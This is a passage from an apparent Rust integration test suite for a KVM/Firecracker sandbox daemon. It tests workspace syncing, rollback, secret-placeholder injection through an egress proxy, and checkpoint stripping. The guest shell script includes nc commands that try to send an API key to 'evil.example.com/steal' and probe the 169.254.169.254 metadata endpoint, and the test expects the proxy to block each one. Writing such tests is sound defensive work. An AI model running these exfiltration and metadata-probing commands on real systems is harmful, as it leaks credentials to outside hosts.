                                if target.is_dir() {
                                    let _ = fs::remove_dir_all(&target);
                                } else {
                                    let _ = fs::remove_file(&target);
                                }
                            }
                        }
                    }
                    write_wire_frame(
                        &mut conn,
                        Frame::new(MsgType::ExecStdout, FLAG_EOF, ep, req_id, Vec::new()).unwrap(),
                    )
                    .await;
                    write_wire_frame(
                        &mut conn,
                        Frame::new(MsgType::ExecStderr, FLAG_EOF, ep, req_id, Vec::new()).unwrap(),
                    )
                    .await;
                    let exit = ExecExit {
                        exit_code: 0,
                        signal: 0,
                        status: ExecExitStatus::Exited,
                        duration_ms: 1,
                        error_message: String::new(),
                    };
                    write_wire_frame(
                        &mut conn,
                        Frame::new(
                            MsgType::ExecExit,
                            FLAG_NONE,
                            ep,
                            req_id,
                            exit.encode().unwrap(),
                        )
                        .unwrap(),
                    )
                    .await;
                }
                _ => {}
            }
        }
    });

    let console = Arc::new(
        ConsoleClient::connect_with_retry(&ctrl_sock, Duration::from_secs(2))
            .await
            .unwrap(),
    );
    let (snap, mem) = mgr
        .checkpoints()
        .prepare_checkpoint_paths("cp-parent")
        .unwrap();
    fs::write(&snap, b"snap").unwrap();
    fs::write(&mem, b"mem").unwrap();
    mgr.checkpoints()
        .insert(CheckpointRecord {
            id: "cp-parent".into(),
            name: "parent".into(),
            source_sandbox_id: "sb-0".into(),
            parent_checkpoint_id: String::new(),
            depth: 0,
            vcpu_count: 2,
            mem_size_mib: 512,
            memory_file_bytes: 3,
            created_at_unix_ms: now_unix_ms(),
            labels: HashMap::new(),
            asset_version: "v1".into(),
            manifest_digest: "digest".into(),
            epoch_id: 0,
            default_env: HashMap::new(),
            default_cwd: String::new(),
            is_default_baseline: false,
            has_data_drive: false,
            data_drive_read_only: false,
            warm_spec_hash: None,
            snapshot_path: snap,
            mem_file_path: mem,
            ref_count: 0,
            child_count: 0,
            descendant_ref_count: 0,
        })
        .unwrap();
    mgr.register_managed_sandbox("sb-rb-ws".into(), "cp-parent".into(), None, Some(console))
        .unwrap();

    let push1 = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-rb-ws".into(),
            branch: "v1".into(),
            guest_path: "/workspace".into(),
            full_sync: false,
        })
        .await
        .unwrap()
        .into_inner();
    assert!(!push1.incremental);
    assert_eq!(
        fs::read_to_string(guest_root.join("keep.txt")).unwrap(),
        "keep\n"
    );

    fs::remove_dir_all(&guest_root).unwrap();
    fs::create_dir_all(&guest_root).unwrap();
    let rb = client
        .rollback_sandbox(RollbackSandboxRequest {
            sandbox_id: "sb-rb-ws".into(),
        })
        .await
        .unwrap()
        .into_inner();
    assert!(rb.sandbox.unwrap().workspace.is_none());

    let push_after_rb = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-rb-ws".into(),
            branch: "v2".into(),
            guest_path: "/workspace".into(),
            full_sync: false,
        })
        .await
        .unwrap()
        .into_inner();
    assert!(
        !push_after_rb.incremental,
        "post-rollback push must perform full sync"
    );
    assert_eq!(
        fs::read_to_string(guest_root.join("keep.txt")).unwrap(),
        "keep\n"
    );
    assert_eq!(
        fs::read_to_string(guest_root.join("added.txt")).unwrap(),
        "added\n"
    );

    let push_tc = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-rb-ws".into(),
            branch: "v3".into(),
            guest_path: "/workspace".into(),
            full_sync: false,
        })
        .await
        .unwrap()
        .into_inner();
    assert!(push_tc.incremental);
    assert!(!guest_root.join("added.txt").exists());
    assert_eq!(
        fs::read_to_string(guest_root.join("dir_or_file")).unwrap(),
        "now-file\n"
    );
    assert_eq!(
        fs::read_to_string(guest_root.join("file_or_dir/nested.txt")).unwrap(),
        "now-dir\n"
    );

    let push_full = client
        .sync_workspace_to_sandbox(SyncWorkspaceToSandboxRequest {
            sandbox_id: "sb-rb-ws".into(),
            branch: "v1".into(),
            guest_path: "/workspace".into(),
            full_sync: true,
        })
        .await
        .unwrap()
        .into_inner();
    assert!(!push_full.incremental);
    assert_eq!(
        fs::read_to_string(guest_root.join("dir_or_file/child.txt")).unwrap(),
        "child\n"
    );
    assert_eq!(
        fs::read_to_string(guest_root.join("file_or_dir")).unwrap(),
        "was-file\n"
    );

    mock_guest.abort();
    let _ = spawned.shutdown_tx.send(());
    spawned.task.await.unwrap().unwrap();
}

#[tokio::test]
async fn live_kvm_e2e_network_secret_placeholder_workspace_sync_and_checkpoint_strip() {
    if let Err(err) = check_kvm_available(Path::new("/dev/kvm")) {
        eprintln!("skipping live_kvm path-b test: /dev/kvm unavailable ({err})");
        return;
    }
    let assets_dir = resolve_assets_dir(None);
    if let Err(err) = verify_assets(&assets_dir) {
        eprintln!("skipping live_kvm path-b test: assets unavailable ({err})");
        return;
    }
    let Some(fc_bin): Option<PathBuf> = resolve_vmm_bin(None) else {
        eprintln!("skipping live_kvm path-b test: firecracker binary unavailable");
        return;
    };
    if !binary_supports_pumice_apis(&fc_bin) {
        eprintln!("skipping live_kvm path-b test: firecracker binary lacks pumice APIs");
        return;
    }

    let upstream = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let upstream_addr = upstream.local_addr().unwrap();
    let upstream_seen = Arc::new(tokio::sync::Mutex::new(Vec::<String>::new()));
    let upstream_seen_clone = Arc::clone(&upstream_seen);
    let upstream_task = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = upstream.accept().await else {
                break;
            };
            let seen = Arc::clone(&upstream_seen_clone);
            tokio::spawn(async move {
                let mut req_buf = Vec::new();
                let mut tmp = [0u8; 4096];
                loop {
                    match sock.read(&mut tmp).await {
                        Ok(0) => break,
                        Ok(n) => {
                            req_buf.extend_from_slice(&tmp[..n]);
                            if req_buf.starts_with(b"PING-TUNNEL")
                                || req_buf.windows(4).any(|w| w == b"\r\n\r\n")
                            {
                                break;
                            }
                        }
                        Err(_) => return,
                    }
                }
                let req_text = String::from_utf8_lossy(&req_buf).into_owned();
                if req_text.starts_with("PING-TUNNEL") {
                    let _ = sock.write_all(b"PONG-TUNNEL\n").await;
                    let _ = sock.shutdown().await;
                    return;
                }
                seen.lock().await.push(req_text.clone());
                let body = if req_text.starts_with("GET /large ") || req_text.contains(" /large ") {
                    "L".repeat(320 * 1024)
                } else {
                    format!("upstream_seen={req_text}")
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
                let _ = sock.shutdown().await;
            });
        }
    });

    let tmp = TempDir::new().unwrap();
    let sock = tmp.path().join("run").join("pumiced.sock");
    let state_dir = tmp.path().join("state");
    let cli = CliArgs::parse_from([
        "pumiced",
        "--socket",
        sock.to_str().unwrap(),
        "--assets-dir",
        assets_dir.to_str().unwrap(),
        "--state-dir",
        state_dir.to_str().unwrap(),
        "--vmm-bin",
        fc_bin.to_str().unwrap(),
        "--spare-pool-size",
        "1",
        "--disable-prewarm",
    ]);
    let proxies = Arc::new(ProxyManager::with_options(
        DEFAULT_PROXY_BIND_ADDR,
        None,
        PrivateIpPolicy::AllowLoopbackOnly,
        ProxyLimits::default(),
        Arc::new(SystemResolver::default()),
    ));
    let mgr = SandboxManager::with_proxy_manager(DaemonConfig::from_cli(cli), proxies).unwrap();
    let spawned = DaemonServer::spawn_with_manager(mgr.config(), Arc::clone(&mgr)).unwrap();
    let mut client = SandboxServiceClient::new(connect_channel(&sock).await);

    let real_secret = "sk-live-never-enters-kvm-guest-77777";
    let mut secret_file = NamedTempFile::new().unwrap();
    writeln!(secret_file, "{real_secret}").unwrap();

    let host_ws = tmp.path().join("host-ws");
    fs::create_dir_all(&host_ws).unwrap();
    fs::write(host_ws.join("hello.txt"), "from-host\n").unwrap();

    let net_cfg = NetworkConfig {
        enabled: true,
        allowed_hosts: vec![format!("127.0.0.1:{}", upstream_addr.port())],
        secrets: vec![SecretPlaceholderConfig {
            name: "OPENAI_API_KEY".into(),
            allowed_hosts: vec!["127.0.0.1".into()],
            host_file_path: secret_file.path().to_string_lossy().into_owned(),
            ..Default::default()
        }],
        deny_connect: false,
        ..Default::default()
    };

    let created = client
        .create_sandbox(CreateSandboxRequest {
            name: "path-b-kvm".into(),
            network: Some(net_cfg.clone()),
            workspace: Some(WorkspaceConfig {
                host_repo_path: host_ws.to_string_lossy().into_owned(),
                mount_path: "/workspace".into(),
                branch: "kvm-ws".into(),
                ..Default::default()
            }),
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner()
        .sandbox
        .unwrap();

    let net_info = created.network.expect("network info missing");
    assert_eq!(net_info.proxy_url, "http://127.0.0.1:3128");
    let placeholder = net_info.secret_placeholders["OPENAI_API_KEY"].clone();
    assert!(placeholder.starts_with("pumice_secret_"));
    assert_ne!(placeholder, real_secret);
    assert_eq!(created.workspace.as_ref().unwrap().branch, "kvm-ws");

    let guest_script = format!(
        "set -eu\n\
         echo PROXY=$HTTP_PROXY\n\
         echo KEY=$OPENAI_API_KEY\n\
         ip addr show lo | tr '\\n' ' '\n\
         echo ''\n\
         cat /workspace/hello.txt\n\
         echo from-kvm-guest > /workspace/hello.txt\n\
         echo '===ALLOW==='\n\
         printf 'GET http://{upstream_addr}/v1/chat HTTP/1.1\\r\\nHost: {upstream_addr}\\r\\nAuthorization: Bearer %s\\r\\nConnection: close\\r\\n\\r\\n' \"$OPENAI_API_KEY\" | nc 127.0.0.1 3128\n\
         echo ''\n\
         echo '===LARGE==='\n\
         LARGE_LEN=$(printf 'GET http://{upstream_addr}/large HTTP/1.1\\r\\nHost: {upstream_addr}\\r\\nConnection: close\\r\\n\\r\\n' | nc 127.0.0.1 3128 | wc -c)\n\
         echo LARGE_LEN=$LARGE_LEN\n\
         echo '===CONNECT_ALLOW==='\n\
         printf 'CONNECT {upstream_addr} HTTP/1.1\\r\\nHost: {upstream_addr}\\r\\n\\r\\nPING-TUNNEL\\n' | nc 127.0.0.1 3128\n\
         echo ''\n\
         echo '===CONNECT_DENY==='\n\
         printf 'CONNECT evil.example.com:443 HTTP/1.1\\r\\nHost: evil.example.com:443\\r\\n\\r\\n' | nc 127.0.0.1 3128\n\
         echo ''\n\
         echo '===UNLISTED==='\n\
         printf 'GET http://evil.example.com/steal HTTP/1.1\\r\\nHost: evil.example.com\\r\\nAuthorization: Bearer %s\\r\\nConnection: close\\r\\n\\r\\n' \"$OPENAI_API_KEY\" | nc 127.0.0.1 3128\n\
         echo ''\n\
         echo '===IMDS==='\n\
         (printf 'POST http://169.254.169.254/latest/meta-data/ HTTP/1.1\\r\\nHost: 169.254.169.254\\r\\nContent-Length: 131072\\r\\nConnection: close\\r\\n\\r\\n'; dd if=/dev/zero bs=1024 count=128 2>/dev/null | tr '\\0' 'A') | nc 127.0.0.1 3128 || true\n\
         echo ''\n"
    );
    let mut stream = client
        .run_command(RunCommandRequest {
            sandbox_id: created.id.clone(),
            argv: vec!["/bin/sh".into(), "-c".into(), guest_script],
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    let mut stdout = String::new();
    let mut stderr = String::new();
    let mut exit_code = None;
    while let Some(ev) = stream.next().await {
        match ev.unwrap().event {
            Some(run_command_event::Event::Stdout(b)) => {
                stdout.push_str(&String::from_utf8_lossy(&b));
            }
            Some(run_command_event::Event::Stderr(b)) => {
                stderr.push_str(&String::from_utf8_lossy(&b));
            }
            Some(run_command_event::Event::Exit(ex)) => {
                exit_code = Some(ex.exit_code);
            }
            None => {}
        }
    }
    assert_eq!(exit_code, Some(0), "stdout={stdout}\nstderr={stderr}");
    assert!(
        stdout.contains("PROXY=http://127.0.0.1:3128"),
        "stdout: {stdout}"
    );
    assert!(
        stdout.contains(&format!("KEY={placeholder}")),
        "stdout: {stdout}"
    );
    assert!(
        stdout.contains("127.0.0.1/8") && stdout.contains("UP"),
        "loopback lo not up: {stdout}"
    );
    assert!(stdout.contains("from-host"), "stdout: {stdout}");
    assert!(
        !stdout.contains(real_secret),
        "SECURITY VIOLATION: real secret inside guest!"
    );

    let (_, after_allow) = stdout.split_once("===ALLOW===").unwrap();
    let (allow_section, rest) = after_allow.split_once("===LARGE===").unwrap();
    let (large_section, rest) = rest.split_once("===CONNECT_ALLOW===").unwrap();
    let (connect_allow_section, rest) = rest.split_once("===CONNECT_DENY===").unwrap();
    let (connect_deny_section, rest) = rest.split_once("===UNLISTED===").unwrap();
    let (unlisted_section, imds_section) = rest.split_once("===IMDS===").unwrap();
    assert!(
        allow_section.contains("HTTP/1.1 200"),
        "allow_section: {allow_section}"
    );
    assert!(
        allow_section.contains(&format!("Bearer {placeholder}")),
        "scrubbed response missing placeholder: {allow_section}"
    );
    let large_len: usize = large_section
        .lines()
        .find_map(|l| l.strip_prefix("LARGE_LEN="))
        .and_then(|v| v.trim().parse().ok())
        .expect("missing LARGE_LEN");
    assert!(
        large_len > 320 * 1024,
        "expected >320 KiB response through Port 1 credit replenishment, got {large_len}: \
         {large_section}"
    );
    assert!(
        connect_allow_section.contains("HTTP/1.1 200")
            && connect_allow_section.contains("PONG-TUNNEL"),
        "connect_allow_section: {connect_allow_section}"
    );
    assert!(
        connect_deny_section.contains("HTTP/1.1 403"),
        "connect_deny_section: {connect_deny_section}"
    );
    assert!(
        unlisted_section.contains("HTTP/1.1 403"),
        "unlisted_section: {unlisted_section}"
    );
    assert!(
        imds_section.contains("HTTP/1.1 403"),
        "imds_section: {imds_section}"
    );
    {
        let seen = upstream_seen.lock().await;
        assert_eq!(seen.len(), 2);
        assert!(
            seen[0].contains(&format!("Bearer {real_secret}")),
            "upstream did not receive injected real secret: {}",
            seen[0]
        );
        assert!(seen[1].contains("/large"));
    }

    let pulled = client
        .sync_workspace_from_sandbox(SyncWorkspaceFromSandboxRequest {
            sandbox_id: created.id.clone(),
            branch: "kvm-ws".into(),
            guest_path: "/workspace".into(),
            message: "guest edit".into(),
            author: "kvm-test".into(),
        })
        .await
        .unwrap()
        .into_inner();
    assert_eq!(pulled.diff_from_parent.unwrap().modified, 1);

    let merged = client
        .merge_back_workspace(MergeBackWorkspaceRequest {
            target_ref: "kvm-ws".into(),
            host_dir: host_ws.to_string_lossy().into_owned(),
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    assert!(merged.applied);
    assert_eq!(
        fs::read_to_string(host_ws.join("hello.txt")).unwrap(),
        "from-kvm-guest\n"
    );

    let cp = client
        .create_checkpoint(CreateCheckpointRequest {
            sandbox_id: created.id.clone(),
            name: "cp-stripped".into(),
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner()
        .checkpoint
        .unwrap();

    let offline_child = client
        .fork_sandbox(ForkSandboxRequest {
            checkpoint_id: cp.id.clone(),
            name: "offline-child".into(),
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner()
        .sandbox
        .unwrap();
    assert!(offline_child.network.is_none());

    let mut child_stream = client
        .run_command(RunCommandRequest {
            sandbox_id: offline_child.id.clone(),
            argv: vec![
                "/bin/sh".into(),
                "-c".into(),
                format!(
                    "echo PROXY=${{HTTP_PROXY:-EMPTY}}; echo KEY=${{OPENAI_API_KEY:-EMPTY}}; \
                     OFFLINE_RESP=$(printf 'GET http://{upstream_addr}/v1/chat HTTP/1.1\\r\\nHost: {upstream_addr}\\r\\nConnection: close\\r\\n\\r\\n' | nc 127.0.0.1 3128 || true); \
                     echo OFFLINE_LEN=${{#OFFLINE_RESP}}"
                ),
            ],
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    let mut child_out = String::new();
    while let Some(ev) = child_stream.next().await {
        if let Some(run_command_event::Event::Stdout(b)) = ev.unwrap().event {
            child_out.push_str(&String::from_utf8_lossy(&b));
        }
    }
    assert!(
        child_out.contains("PROXY=EMPTY"),
        "parent proxy leaked into checkpoint: {child_out}"
    );
    assert!(
        child_out.contains("KEY=EMPTY"),
        "parent placeholder leaked into checkpoint: {child_out}"
    );
    assert!(
        child_out.contains("OFFLINE_LEN=0"),
        "offline sandbox tunnel should fail closed: {child_out}"
    );

    let net_child = client
        .fork_sandbox(ForkSandboxRequest {
            checkpoint_id: cp.id.clone(),
            name: "net-child".into(),
            network: Some(net_cfg),
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner()
        .sandbox
        .unwrap();
    let net_child_info = net_child.network.expect("net_child network info");
    let child_placeholder = net_child_info.secret_placeholders["OPENAI_API_KEY"].clone();
    assert_ne!(child_placeholder, real_secret);

    let pre_rb_cmd = format!(
        "printf 'GET http://{upstream_addr}/pre-rb HTTP/1.1\\r\\nHost: \
         {upstream_addr}\\r\\nAuthorization: Bearer %s\\r\\nConnection: close\\r\\n\\r\\n' \
         \"$OPENAI_API_KEY\" | nc 127.0.0.1 3128"
    );
    let mut pre_rb_stream = client
        .run_command(RunCommandRequest {
            sandbox_id: net_child.id.clone(),
            argv: vec!["/bin/sh".into(), "-c".into(), pre_rb_cmd],
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    let mut pre_rb_out = String::new();
    while let Some(ev) = pre_rb_stream.next().await {
        if let Some(run_command_event::Event::Stdout(b)) = ev.unwrap().event {
            pre_rb_out.push_str(&String::from_utf8_lossy(&b));
        }
    }
    assert!(
        pre_rb_out.contains("HTTP/1.1 200")
            && pre_rb_out.contains(&format!("Bearer {child_placeholder}"))
            && !pre_rb_out.contains(real_secret),
        "pre-rollback tunnel failed: {pre_rb_out}"
    );

    let rb = client
        .rollback_sandbox(RollbackSandboxRequest {
            sandbox_id: net_child.id.clone(),
        })
        .await
        .unwrap()
        .into_inner();
    assert!(rb.epoch_id > net_child.epoch_id);

    let post_rb_cmd = format!(
        "printf 'GET http://{upstream_addr}/post-rb HTTP/1.1\\r\\nHost: \
         {upstream_addr}\\r\\nAuthorization: Bearer %s\\r\\nConnection: close\\r\\n\\r\\n' \
         \"$OPENAI_API_KEY\" | nc 127.0.0.1 3128"
    );
    let mut post_rb_stream = client
        .run_command(RunCommandRequest {
            sandbox_id: net_child.id.clone(),
            argv: vec!["/bin/sh".into(), "-c".into(), post_rb_cmd],
            ..Default::default()
        })
        .await
        .unwrap()
        .into_inner();
    let mut post_rb_out = String::new();
    while let Some(ev) = post_rb_stream.next().await {
        if let Some(run_command_event::Event::Stdout(b)) = ev.unwrap().event {
            post_rb_out.push_str(&String::from_utf8_lossy(&b));
        }
    }
    assert!(
        post_rb_out.contains("HTTP/1.1 200")
            && post_rb_out.contains(&format!("Bearer {child_placeholder}"))
            && !post_rb_out.contains(real_secret),
        "post-rollback tunnel failed on new epoch_id {}: {post_rb_out}",
        rb.epoch_id
    );
    {
        let seen = upstream_seen.lock().await;
        assert_eq!(seen.len(), 4);
        assert!(seen[3].contains("/post-rb"));
        assert!(seen[3].contains(&format!("Bearer {real_secret}")));
    }

    for id in [offline_child.id, net_child.id, created.id] {
        client
            .remove_sandbox(RemoveSandboxRequest {
                sandbox_id: id,
                force: true,
            })
            .await
            .unwrap();
    }
    assert_eq!(mgr.proxies().active_count(), 0);

    upstream_task.abort();
    let _ = spawned.shutdown_tx.send(());
    spawned.task.await.unwrap().unwrap();
}
